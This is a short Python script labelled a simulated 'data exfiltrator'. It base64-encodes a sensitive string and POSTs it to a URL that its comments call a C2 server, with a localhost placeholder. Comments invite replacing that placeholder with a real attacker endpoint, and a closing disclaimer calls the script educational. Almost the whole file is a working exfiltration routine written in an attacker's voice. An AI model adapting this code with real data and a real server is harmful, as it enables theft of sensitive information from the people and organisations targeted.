import requests
import json
import base64

def exfiltrate_data(data, target_url):
    """
    Simulates exfiltrating data to a remote server.
    In a real-world scenario, this would send sensitive data.
    """
    try:
        # Encode data to base64 to simulate obfuscation/encryption
        encoded_data = base64.b64encode(data.encode('utf-8')).decode('utf-8')
        
        payload = {
            'exfiltrated_data': encoded_data
        }
        
        # In a real scenario, replace this with the actual C2 server URL
        response = requests.post(target_url, json=payload, timeout=5)
        
        if response.status_code == 200:
            print(f"[+] Data exfiltration successful to {target_url}")
            print(f"[+] Server response: {response.text}")
        else:
            print(f"[-] Data exfiltration failed. Status code: {response.status_code}")
            print(f"[-] Server response: {response.text}")
            
    except requests.exceptions.RequestException as e:
        print(f"[-] Error during data exfiltration: {e}")
    except Exception as e:
        print(f"[-] An unexpected error occurred: {e}")

if __name__ == "__main__":
    print("--- Data Exfiltrator (Simulated) ---")
    
    # Example usage:
    sensitive_info = "This is highly sensitive information that should not be leaked."
    
    # Placeholder for a real C2 server or data collection endpoint
    # In a real scenario, this would be a URL controlled by the attacker.
    c2_server_url = "http://localhost:8080/upload"
    
    print(f"[*] Attempting to exfiltrate: '{sensitive_info}' to {c2_server_url}")
    exfiltrate_data(sensitive_info, c2_server_url)
    
    print("\n[!] Disclaimer: This script is for educational and simulated purposes only.")
    print("[!] Unauthorized data exfiltration is illegal and unethical.")